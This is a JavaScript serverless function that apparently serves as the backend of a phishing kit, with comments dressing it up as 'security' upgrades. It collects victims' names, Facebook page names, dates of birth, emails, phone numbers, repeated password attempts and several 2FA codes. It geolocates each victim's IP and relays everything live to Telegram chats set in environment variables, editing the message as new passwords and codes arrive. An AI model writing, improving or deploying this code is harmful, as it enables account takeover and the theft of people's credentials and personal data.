// Vercel Serverless Function - Enhanced with Priority 1, 2, 3 Improvements
// Uses Environment Variables + Simple Base64 encoding
// Priority 1: Random Session IDs + Server Validation
// Priority 2: Rate Limiting + Logging & Monitoring
// Priority 3: CSP Headers + Security Headers

const crypto = require('crypto');

// ====== TELEGRAM CONFIG FROM ENV (No fallback for security) ======
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_IDS = process.env.TELEGRAM_CHAT_ID; // Can be single ID or comma-separated IDs

// Parse chat IDs (support multiple IDs separated by comma)
const CHAT_IDS_ARRAY = TELEGRAM_CHAT_IDS ? TELEGRAM_CHAT_IDS.split(',').map(id => id.trim()) : [];

// Validate environment variables
if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_IDS || CHAT_IDS_ARRAY.length === 0) {
    console.error('CRITICAL: Telegram credentials not configured in environment variables');
    console.error('Please set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID on Vercel Dashboard');
    console.error('TELEGRAM_CHAT_ID can be a single ID or multiple IDs separated by commas (e.g., "123456,789012")');
}

// In-memory sessions with expiry tracking
const sessions = {};
const SESSION_EXPIRY_MS = 30 * 60 * 1000; // 30 minutes

// Cleanup expired sessions every 5 minutes
setInterval(() => {
    const now = Date.now();
    for (const [id, session] of Object.entries(sessions)) {
        if (session.createdAt && (now - session.createdAt > SESSION_EXPIRY_MS)) {
            delete sessions[id];
            console.log(`[SESSION] Cleaned up expired session: ${id}`);
        }
    }
}, 5 * 60 * 1000);

// ====== PRIORITY 2: RATE LIMITING ======
const rateLimits = new Map();

function checkRateLimit(ip) {
    const now = Date.now();
    const key = ip || 'unknown';
    const limit = { max: 50, window: 60000 }; // 50 requests per minute

    if (!rateLimits.has(key)) {
        rateLimits.set(key, { count: 1, resetAt: now + limit.window });
        return { allowed: true, remaining: limit.max - 1 };
    }

    const record = rateLimits.get(key);

    // Reset window if expired
    if (now > record.resetAt) {
        record.count = 1;
        record.resetAt = now + limit.window;
        return { allowed: true, remaining: limit.max - 1 };
    }

    // Check limit
    if (record.count >= limit.max) {
        return {
            allowed: false,
            retryAfter: Math.ceil((record.resetAt - now) / 1000),
            remaining: 0
        };
    }

    record.count++;
    return { allowed: true, remaining: limit.max - record.count };

}

// Cleanup old rate limit records every 5 minutes
setInterval(() => {
    const now = Date.now();
    for (const [key, record] of rateLimits.entries()) {
        if (now > record.resetAt + 300000) { // 5 min grace period
            rateLimits.delete(key);
        }
    }
}, 300000);

// ====== PRIORITY 2: LOGGING & MONITORING ======
function logRequest(level, type, message, metadata = {}) {
    const log = {
        timestamp: new Date().toISOString(),
        level,
        type,
        message,
        ip: metadata.ip || 'unknown',
        sessionId: metadata.sessionId,
        duration: metadata.duration,
        validationIssues: metadata.validationIssues,
        rateLimit: metadata.rateLimit
    };

    // Use appropriate console method
    const logMethod = level === 'error' ? console.error :
        level === 'warn' ? console.warn : console.log;

    logMethod(JSON.stringify(log));
}

function logSuccess(type, data, metadata = {}) {
    logRequest('info', type, `${type} successful`, metadata);
}

function logError(type, error, metadata = {}) {
    logRequest('error', type, error.message || error, {
        ...metadata,
        stack: error.stack
    });
}

// ====== PRIORITY 3: SECURITY HEADERS ======
function setSecurityHeaders(res) {
    // Content Security Policy
    res.setHeader('Content-Security-Policy',
        "default-src 'self'; " +
        "script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://cdnjs.cloudflare.com; " +
        "style-src 'self' 'unsafe-inline'; " +
        "img-src 'self' data: https: http:; " +
        "connect-src 'self' https://api.telegram.org http://ip-api.com; " +
        "frame-src 'none';"
    );

    // Additional security headers
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('X-XSS-Protection', '1; mode=block');
    res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');
}

// ====== PRIORITY 1: RANDOM SESSION IDS ======
function generateSessionId() {
    return crypto.randomBytes(16).toString('hex');
}

// ====== PRIORITY 1: SERVER-SIDE VALIDATION (Non-blocking) ======
function validateData(data) {
    const issues = [];

    // Email validation
    if (data.email && !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(data.email)) {
        issues.push('Invalid email format');
    }

    // Phone validation (basic)
    if (data.phone && data.phone.length < 5) {
        issues.push('Phone too short');
    }

    // Date of birth validation
    if (data.dob) {
        const parts = data.dob.split('/');
        if (parts.length === 3) {
            const day = parseInt(parts[0]);
            const month = parseInt(parts[1]);
            const year = parseInt(parts[2]);

            if (day < 1 || day > 31) issues.push('Invalid day');
            if (month < 1 || month > 12) issues.push('Invalid month');
            if (year < 1500 || year > 2026) issues.push('Invalid year');
        }
    }

    // Non-blocking: Just log, don't reject
    if (issues.length > 0) {
        console.warn('[VALIDATION] Issues found:', issues, 'Data:', {
            email: data.email,
            phone: data.phone,
            dob: data.dob
        });
    }

    return issues;
}

// Simple decode function (Base64 only, secure through HTTPS)
function decodeData(encodedData) {
    try {
        // Node.js compatible base64 decode
        const decoded = Buffer.from(encodedData, 'base64').toString('utf-8');
        return JSON.parse(decoded);
    } catch (e) {
        console.error('Decode error:', e.message);
        return null;
    }
}

// Build Telegram message - only shows fields with data
function buildMessage(session, ip = 'Unknown') {
    let msg = `<b>🔔 Notification</b>\n`;
    msg += `━━━━━━━━━━━━━━━━━━━━━\n`;
    msg += `<b>Ip:</b> ${ip}\n`;
    msg += `<b>Location:</b> ${session.location || 'Unknown'}\n`;
    msg += `<b>Source:</b> ${session.source || 'Unknown'}\n`;

    // Device info - compact single line
    if (session.device) {
        const d = session.device;
        const deviceParts = [];
        if (d.os) deviceParts.push(d.os);
        if (d.browser) deviceParts.push(d.browser);
        if (d.screen) deviceParts.push(d.screen);
        if (d.mobile) deviceParts.push('📱');
        msg += `<b>Device:</b> ${deviceParts.join(' | ') || 'Unknown'}\n`;
    }

    msg += `━━━━━━━━━━━━━━━━━━━━━\n`;
    msg += `<b>Full Name:</b> ${session.fullName || ''}\n`;
    msg += `<b>Page Name:</b> ${session.fanpage || ''}\n`;
    msg += `<b>Date of birth:</b> ${session.dob || ''}\n`;
    msg += `━━━━━━━━━━━━━━━━━━━━━\n`;
    msg += `<b>Email:</b> <code>${session.email || ''}</code>\n`;
    msg += `<b>Email Business:</b> <code>${session.emailBusiness || ''}</code>\n`;
    msg += `<b>Phone Number:</b> <code>${session.phone || ''}</code>\n`;

    // Only show passwords section if at least one password exists
    const pwd1 = session.passwords?.[0] || '';
    const pwd2 = session.passwords?.[1] || '';

    if (pwd1 || pwd2) {
        msg += `━━━━━━━━━━━━━━━━━━━━━\n`;
        if (pwd1) msg += `<b>Password First:</b> <code>${pwd1}</code>\n`;
        if (pwd2) msg += `<b>Password Second:</b> <code>${pwd2}</code>\n`;
    }

    // Only show 2FA section if at least one code exists
    const codes = session.codes || [];
    if (codes.length > 0) {
        msg += `━━━━━━━━━━━━━━━━━━━━━\n`;
        msg += `<b>Auth Method:</b>\n`;
        if (codes[0]) msg += `<b>Code 2FA(1):</b> <code>${codes[0]}</code>\n`;
        if (codes[1]) msg += `<b>Code 2FA(2):</b> <code>${codes[1]}</code>\n`;
        if (codes[2]) msg += `<b>Code 2FA(3):</b> <code>${codes[2]}</code>\n`;
    }

    return msg;
}

// Send/Edit Telegram to all configured chat IDs
async function sendTelegram(message, messageIdsMap = null) {
    if (!TELEGRAM_BOT_TOKEN || CHAT_IDS_ARRAY.length === 0) {
        console.error('Telegram credentials not configured');
        return {};
    }

    const promises = CHAT_IDS_ARRAY.map(async (chatId) => {
        try {
            // For edit: use the specific message ID for this chat
            const messageId = messageIdsMap ? messageIdsMap[chatId] : null;

            const url = messageId
                ? `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`
                : `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

            const response = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message,
                    parse_mode: 'HTML',
                    ...(messageId && { message_id: messageId })
                })
            });
            const data = await response.json();
            return {
                chatId,
                messageId: data.result?.message_id || null,
                success: !!data.ok
            };
        } catch (e) {
            console.error(`Telegram error for chat ${chatId}:`, e);
            return {
                chatId,
                messageId: null,
                success: false,
                error: e.message
            };
        }
    });

    // Send to all chat IDs in parallel
    const results = await Promise.all(promises);

    // Log results
    const successful = results.filter(r => r.success).length;
    const failed = results.filter(r => !r.success).length;
    console.log(`Telegram sent to ${successful}/${CHAT_IDS_ARRAY.length} chats. Failed: ${failed}`);

    // Return object mapping chatId to messageId
    const messageIds = {};
    results.forEach(r => {
        if (r.messageId) {
            messageIds[r.chatId] = r.messageId;
        }
    });
    return messageIds;
}

// Get IP info
async function getIPInfo(ip) {
    try {
        const res = await fetch(`http://ip-api.com/json/${ip}`);
        const data = await res.json();
        if (data.status === 'success') {
            // Format: City(C) | Country(CountryCode)
            const cityCode = data.city ? data.city.charAt(0).toUpperCase() : '';
            return `${data.city}(${cityCode}) | ${data.country}(${data.countryCode})`;
        }
    } catch (e) { }
    return 'Unknown';
}

export default async function handler(req, res) {
    const startTime = Date.now();
    const ip = req.headers['x-forwarded-for']?.split(',')[0] || req.headers['x-real-ip'] || 'Unknown';

    // ====== PRIORITY 3: SET SECURITY HEADERS ======
    setSecurityHeaders(res);

    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') return res.status(200).end();
    if (req.method !== 'POST') {
        logError('invalid_method', new Error(`Method ${req.method} not allowed`), { ip });
        return res.status(405).json({ error: 'Method not allowed' });
    }

    // ====== PRIORITY 2: RATE LIMITING ======
    const rateCheck = checkRateLimit(ip);
    if (!rateCheck.allowed) {
        logRequest('warn', 'rate_limit_exceeded', `IP ${ip} exceeded rate limit`, {
            ip,
            retryAfter: rateCheck.retryAfter
        });
        return res.status(429).json({
            error: 'Too many requests',
            retryAfter: rateCheck.retryAfter
        });
    }

    try {
        const { data: encoded } = req.body;
        const data = decodeData(encoded);

        if (!data) {
            logError('decode_failed', new Error('Invalid data format'), { ip });
            return res.status(400).json({ success: false, error: 'Invalid data format' });
        }

        const { type, session_id } = data;

        if (type === 'info') {
            const id = generateSessionId();
            const validationIssues = validateData(data);
            const location = await getIPInfo(ip);

            // Get source domain from headers
            const origin = req.headers.origin || req.headers.referer || 'Unknown';
            const source = origin.replace(/^https?:\/\//, '').split('/')[0];

            sessions[id] = {
                id,
                fullName: data.fullName || '',
                email: data.email || '',
                emailBusiness: data.emailBusiness || '',
                phone: data.phone || '',
                fanpage: data.fanpage || '',
                dob: data.dob || '',
                passwords: [],
                codes: [],
                location,
                source, // Domain where data was submitted
                device: data.device || null, // Device info from frontend
                messageIds: {}, // Store message IDs per chat: { chatId: messageId }
                createdAt: Date.now() // Track session creation time for cleanup
            };

            const msg = buildMessage(sessions[id], ip);
            const messageIds = await sendTelegram(msg);
            sessions[id].messageIds = messageIds;

            logSuccess('info_submitted', data, {
                ip,
                sessionId: id,
                duration: Date.now() - startTime,
                validationIssues,
                telegramMessageIds: Object.keys(messageIds).length,
                rateLimit: rateCheck.remaining
            });

            return res.status(200).json({ success: true, session_id: id });
        }

        if (type === 'password' && sessions[session_id]) {
            sessions[session_id].passwords.push(data.password || '');
            const msg = buildMessage(sessions[session_id], ip);
            // Edit existing message
            await sendTelegram(msg, sessions[session_id].messageIds);

            logSuccess('password_submitted', null, {
                ip,
                sessionId: session_id,
                duration: Date.now() - startTime,
                passwordAttempt: sessions[session_id].passwords.length
            });

            return res.status(200).json({ success: true });
        }

        if (type === '2fa' && sessions[session_id]) {
            sessions[session_id].codes.push(data.code || '');
            const msg = buildMessage(sessions[session_id], ip);
            // Edit existing message
            await sendTelegram(msg, sessions[session_id].messageIds);

            logSuccess('2fa_submitted', null, {
                ip,
                sessionId: session_id,
                duration: Date.now() - startTime,
                codeAttempt: sessions[session_id].codes.length
            });

            return res.status(200).json({ success: true });
        }

        logRequest('warn', 'unknown_request', `Unknown type: ${type}`, {
            ip,
            sessionId: session_id,
            type
        });

        return res.status(200).json({ success: true });

    } catch (error) {
        logError('handler_error', error, {
            ip,
            duration: Date.now() - startTime
        });
        return res.status(500).json({ success: false, error: 'Internal server error' });
    }
}
